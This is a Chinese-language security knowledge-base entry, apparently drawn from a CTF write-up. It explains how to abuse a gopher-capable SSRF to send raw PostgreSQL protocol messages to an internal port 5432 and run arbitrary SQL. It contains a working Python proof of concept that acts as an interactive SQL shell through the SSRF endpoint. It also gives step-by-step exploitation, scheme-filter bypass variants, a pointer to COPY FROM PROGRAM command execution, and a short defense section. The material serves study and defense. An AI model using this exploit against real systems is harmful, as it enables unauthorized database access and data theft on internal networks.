---
id: web-generic-ssrf-gopher-postgresql-startup-query-termination
title: SSRF gopher 直连 PostgreSQL 5432：手写 Startup/Query/Termination 消息（长度字段、hex 编码）执行任意 SQL
type: scenario
domain: web
path: web/generic/ssrf
technique: gopher-postgresql-startup-query-termination
tags:
- ssrf
- gopher
- postgresql
- protocol
- tcp
- sql
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V989
  verified_at: '2026-11-21T16:30:40+08:00'
  notes: 已对照原文核对：StartupMessage 85 字节（协议 3.0、user=honeysingh、database=gosqlv3、application_name=psql、client_encoding=UTF8）、Simple Query 0x51 长度=SQL+5、Termination 0x58 长度4、每字节 %%XX 编码拼 gopher URL 均与原文正文和 Wireshark 截图一致；122 字符限制说明与脚本一致。未在真实 SSRF 目标复测；原文仅给挑战环境 PostgreSQL 9.5.21，无受影响区间，affected_versions 已清空。
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-postgresql-startup-query-termination/
draft: false
kb_aliases:
- gopher 打 PostgreSQL
- SSRF PostgreSQL 5432
- PostgreSQL 协议 gopher
- Startup message 重放
- Simple Query 协议构造
- GoSQLv3 gopher
---

## 一句话结论

拿到支持 gopher 的 SSRF 后，可以按 PostgreSQL 前端协议手写「StartupMessage（长度 + 协议 3.0 + user/database 等键值对）+ Simple Query（'Q' + 长度 + SQL + 0x00）+ Termination（'X' + 长度 4）」三段字节流，转成 `gopher://127.0.0.1:5432/_%XX%XX...` 提交，让内网 PostgreSQL 以已知用户身份执行任意 SQL，查询结果随 TCP 响应回显。

## 原理

- **gopher 可发送任意 TCP 字节**：`gopher://host:port/_<数据>` 会把 URL 里的数据（经 %XX 解码）原样写入 TCP 连接，天然适合与文本/二进制协议服务交互；对 SSRF 点而言，curl 支持的 gopher 协议即等于「任意内网 TCP 任意报文」。
- **PostgreSQL 前端协议消息结构**：每条消息由 1 字节类型 + 4 字节大端长度（含长度字段自身）+ 负载组成。连接建立时的 StartupMessage 没有类型字节，直接以 4 字节长度开头，后接协议版本 `00 03 00 00`（3.0），再接若干 `key\0value\0`，以 `\0` 结束；本挑战的 StartupMessage 总长 85 字节，参数为 `user=honeysingh`、`database=gosqlv3`、`application_name=psql`、`client_encoding=UTF8`。
- **查询消息**：类型字节 `0x51`（'Q'，Simple Query），4 字节长度 = SQL 长度 + 4（长度字段）+ 1（结尾 0x00），随后是 SQL 文本和 0x00；如 `SELECT 1;` 为 `51 00 00 00 0e 53 45 4c 45 43 54 20 31 3b 00`。
- **结束消息**：`0x58`（'X'）+ 长度 4（`58 00 00 00 04`），通知服务端断开。
- **认证前提**：StartupMessage 的用户名与数据库名必须真实存在，且 pg_hba 对该来源配置了可接受的认证方式（如 trust/密码）；文章先通过 SQL 注入外带出 `USER` 与 `current_database()`，再据此构造 StartupMessage；若配置了密码认证，则需要 SCRAM/MD5 认证报文（Gopherus 的 PostgreSQL 模块等工具可生成，本挑战为直接可用）。
- **为什么回显**：SSRF 点把 curl 拿到响应的原始内容回显到页面；PostgreSQL 在查询成功后返回 RowDescription/DataRow 等响应报文，内含查询结果（可能夹带协议头，但可读）。
- **长度与编码限制**：SQL 长度写进 4 字节长度字段本身无妨，但文章脚本把 `query_len = len(query)+5` 转成单字节十六进制字符串拼接，超过一定长度会破坏十六进制串，因此限定 query ≤ 122 字符；更长 SQL 需分多条 Query 或正确做变长编码。

## 触发条件

- 存在 SSRF，且请求库/协议栈允许 gopher（curl 支持；黑名单只挡小写 `gopher` 时可尝试大小写/分隔符变体）。
- 内网可达目标 PostgreSQL 端口（默认 5432），且 SSRF 点能返回原始响应（盲目 SSRF 只能执行无法读回显）。
- 已知可用的数据库用户名与库名（可通过前置 SQL 注入、默认口令、配置泄露获得），pg_hba 对该连接方式放行。
- SSRF 点对 URL 长度有限制时，需要把报文压缩在限制内或分段发送。

## 利用步骤

1. 枚举 SSRF 支持的协议：逐个提交 `http/https/gopher/dict/telnet/ldap/file` 等 scheme，观察错误差异；`file://` 若被特殊拦截不影响 gopher 判断。
2. 验证 gopher 可达性与端口：`gopher://127.0.0.1:5432` 若连接挂起等待更多数据（而非立即 connection refused），说明端口开放且为 PostgreSQL。
3. 本地生成报文：起一个同版本 PostgreSQL，用 `psql -h 127.0.0.1 -U <user> -d "dbname=<db> sslmode=disable" -c "SELECT 1;"` 发起连接，tcpdump/Wireshark 抓取 Startup + Query + Termination 三段字节；或按协议手工构造。
4. 把字节流转成十六进制，每两个字符加 %，拼成 `gopher://127.0.0.1:5432/_%XX...`；查询内容变化时重新计算 Query 段长度字段。
5. 通过 SSRF 的 POST 参数提交 URL，读取响应中的 DataRow；逐条执行 `SELECT grantee,table_name,privilege_type FROM information_schema.role_table_grants`、`SELECT * FROM <表>` 等语句完成数据读取。
6. 若数据库用户具备相应权限，可进一步尝试 `COPY ... FROM PROGRAM` 或扩展安装等命令执行路径（文章未演示，官方 writeup 提及）。

## PoC

```python
import binascii, requests

def encode(s):
    # 每字节 %XX 编码，拼成 gopher URL
    return "gopher://127.0.0.1:5432/_%" + "%".join([s[i:i+2] for i in range(0, len(s), 2)])

url = "http://target/ssrf.php"   # 接收 url 参数并 curl 的端点

while True:
    query = input("SQL> ")
    if len(query) > 122:          # 文章脚本的单字节长度限制
        continue
    query_hex = binascii.hexlify(query.encode()).decode()
    query_len_packet = binascii.hexlify(chr(len(query) + 5).encode()).decode()

    # Startup: user=honeysingh database=gosqlv3 application_name=psql client_encoding=UTF8 (长度 85)
    packet  = "00000055000300007573657200686f6e657973696e676800646174616261736500676f73716c7633006170706c69636174696f6e5f6e616d65007073716c00636c69656e745f656e636f64696e6700555446380000"
    # Simple Query: 'Q'(51) + length + SQL + 00
    packet += f"51000000{query_len_packet}{query_hex}00"
    # Termination: 'X'(58) + length 4
    packet += "5800000004"

    r = requests.post(url, data={'url': encode(packet)})
    print(r.text)
```

```text
# 抓包见到的报文形态（Wireshark）
Startup message : Length 85, Protocol 3.0, user=honeysingh, database=gosqlv3, application_name=psql, client_encoding=UTF8
Simple query    : Length 14, Query = SELECT 1;   -> 51 00 00 00 0e 53 45 4c 45 43 54 20 31 3b 00
Termination     : Length 4                       -> 58 00 00 00 04
```

## 变体与关联

- **其他协议**：gopher 打 MySQL（`web-generic-ssrf-curl-gopher-mysql-tcpdump-replay`、`web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol`）、Redis（`web-generic-ssrf-redis-inline-protocol-crlf`）、FastCGI（`web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend`）；思路均为「抓真实会话字节 → %XX 重放」。
- **工具**：Gopherus 提供 MySQL/Redis/FastCGI/PostgreSQL 等模块；文章发表时其 PostgreSQL 模块尚未更新，故手工构造。
- **前置条件获取**：用户名/库名通常来自同站 SQL 注入（见 `web-generic-sqli-postgresql-blacklist-identifier-dollar-lpad-splitpart` 的 GoSQLv3 题目）或配置文件泄露。
- **gopher 被过滤**：可用大小写 `Gopher://`、`gopher:/{host:port}` 分隔符变体（见 `web-generic-ssrf-scheme-filter-case-and-delimiter-variant-bypass`）。

## 检测与防御

- 出站请求禁止 gopher/dict/file 等非必要协议，只允许 http/https 白名单域名/IP。
- 数据库不应对 Web 服务器所在网络随意开放 trust 认证；pg_hba 限制来源并强制口令认证。
- 监控 Web 进程发起的 5432 直连与异常 gopher 请求；对 SSRF 回显内容做协议识别（PostgreSQL 错误/DataRow 特征）。
- 限制数据库账号权限（非 superuser），关闭不必要的 `COPY PROGRAM` 权限。
